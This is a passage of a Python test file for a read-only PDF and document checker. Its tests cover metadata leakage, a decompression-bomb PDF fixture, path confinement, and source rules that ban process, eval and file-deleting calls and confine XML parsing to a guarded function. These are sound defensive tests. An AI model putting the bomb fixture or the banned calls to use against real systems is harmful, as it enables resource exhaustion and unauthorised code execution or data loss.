        objects = [ob.CATALOG, ob.PAGES, ob.PAGE,
                   b"<< /FT /Tx /T (field) >>",
                   b"<< /Type /Annot /Subtype /Redact /Rect [0 0 1 1] >>",
                   b"<< /Type /FontDescriptor /FontName /InventedSans >>",
                   b"<< /Type /Font /BaseFont /InventedSans /FontDescriptor 6 0 R >>",
                   b"<< /Author (%s) /Title (t) >>" % SECRET.encode()]
        path = self.pdf("forms.pdf", objects)
        code, result, out = self.scan(path)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertEqual(found["form-fields"]["count"], 1)
        self.assertEqual(found["unapplied-redaction"]["severity"], "warning")
        self.assertEqual(found["fonts-not-embedded"]["count"], 1)
        self.assertEqual(found["document-information"]["count"], 2)
        self.assertNotIn(SECRET, out)
        self.assertNotIn("InventedSans", out)
        _, _, out = self.scan(path, "--allow-values")
        self.assertIn("InventedSans", out)
        self.assertNotIn(SECRET, out)

    def test_not_a_pdf(self):
        path = self.path("no.pdf")
        with open(path, "w") as fh:
            fh.write("invented text, no header")
        code, result, _ = self.scan(path)
        self.assertEqual(code, 2)
        self.assertIn("not a PDF", result["refused"])

    def test_object_stream_is_opened_with_a_cap(self):
        filler = b"<< /Type /Filler /Pad (" + b" " * (33 * 1024 * 1024) + b") >>"
        path = self.pdf("bomb.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE], stream_objects=[filler])
        self.assertLess(os.path.getsize(path), 1024 * 1024)
        code, result, _ = self.scan(path)
        self.assertEqual(code, 1)
        self.assertIn("only its start was read", codes(result)["not-fully-read"]["note"])

    def test_outside_the_root(self):
        other = tempfile.TemporaryDirectory()
        self.addCleanup(other.cleanup)
        path = ob.pdf(os.path.join(os.path.realpath(other.name), "away.pdf"), [ob.CATALOG, ob.PAGES, ob.PAGE])
        code, out, _ = run("pdf_check.py", path, "--root", self.dir, cwd=self.dir)
        self.assertEqual(code, 2)
        self.assertIn("outside", out)


class SourceRules(unittest.TestCase):
    """The commands read files and print; they start nothing and contact nothing."""

    # Every module the commands may import. Anything else, a process, network or
    # foreign-code module included, fails this test.
    ALLOWED_MODULES = {"__future__", "_ooxml", "argparse", "collections", "difflib", "hashlib", "json", "os",
                       "posixpath", "re", "stat", "struct", "sys", "unicodedata", "xml", "zipfile", "zlib"}
    # Calls that parse XML. Only _ooxml.parse_xml, which refuses a document type, may make them.
    XML_PARSING = {"fromstring", "fromstringlist", "XML", "XMLID", "XMLParser", "XMLPullParser", "iterparse",
                   "parse", "parseString", "ParserCreate", "Parse", "ParseFile", "TreeBuilder"}
    BANNED_CALLS = {"exec", "eval", "compile", "__import__"}
    BANNED_OS_CALLS = {"system", "popen", "spawnv", "spawnl", "execv", "execl", "fork", "remove", "unlink",
                       "rmdir", "rename", "replace", "chmod", "makedirs", "mkdir", "symlink", "truncate"}

    def sources(self):
        for name in sorted(os.listdir(SCRIPTS)):
            if name.endswith(".py"):
                with open(os.path.join(SCRIPTS, name), encoding="utf-8") as fh:
                    yield name, ast.parse(fh.read())

    def test_no_process_network_or_write_calls(self):
        seen = 0
        for name, tree in self.sources():
            seen += 1
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for alias in node.names:
                        self.assertIn(alias.name.split(".")[0], self.ALLOWED_MODULES, name)
                elif isinstance(node, ast.ImportFrom):
                    self.assertIn((node.module or "").split(".")[0], self.ALLOWED_MODULES, name)
                elif isinstance(node, ast.Call):
                    func = node.func
                    where = "%s line %d" % (name, node.lineno)
                    if isinstance(func, ast.Name):
                        self.assertNotIn(func.id, self.BANNED_CALLS, where)
                    if isinstance(func, ast.Attribute) and isinstance(func.value, ast.Name) and func.value.id == "os":
                        self.assertNotIn(func.attr, self.BANNED_OS_CALLS, where)
                    called = func.attr if isinstance(func, ast.Attribute) else getattr(func, "id", "")
                    if called in ("open", "ZipFile") and len(node.args) > 1:
                        mode = node.args[1]
                        self.assertTrue(isinstance(mode, ast.Constant) and mode.value in ("r", "rb"),
                                        "%s opens a file for writing" % where)
                    for kw in node.keywords:
                        if called in ("open", "ZipFile") and kw.arg == "mode":
                            self.assertTrue(isinstance(kw.value, ast.Constant) and kw.value.value in ("r", "rb"),
                                            "%s opens a file for writing" % where)
        self.assertEqual(seen, 4)

    def test_xml_is_parsed_only_by_the_refusing_function(self):
        inside_guard = set()
        for name, tree in self.sources():
            guarded = set()
            for node in ast.walk(tree):
                if name == "_ooxml.py" and isinstance(node, ast.FunctionDef) and node.name == "parse_xml":
                    guarded = {id(n) for n in ast.walk(node)}
            for node in ast.walk(tree):
                if isinstance(node, (ast.Import, ast.ImportFrom)):
                    modules = [a.name for a in node.names] if isinstance(node, ast.Import) else [node.module or ""]
                    for module in modules:
                        self.assertFalse(module.startswith(("xml.dom", "xml.sax")), "%s imports %s" % (name, module))
                elif isinstance(node, ast.Call):
                    func = node.func
                    called = func.attr if isinstance(func, ast.Attribute) else getattr(func, "id", "")
                    if called in self.XML_PARSING:
                        self.assertIn(id(node), guarded, "%s line %d parses XML outside parse_xml" % (name, node.lineno))
                        inside_guard.add(called)
        self.assertEqual(inside_guard, {"ParserCreate", "Parse", "fromstring"})


if __name__ == "__main__":
    unittest.main()
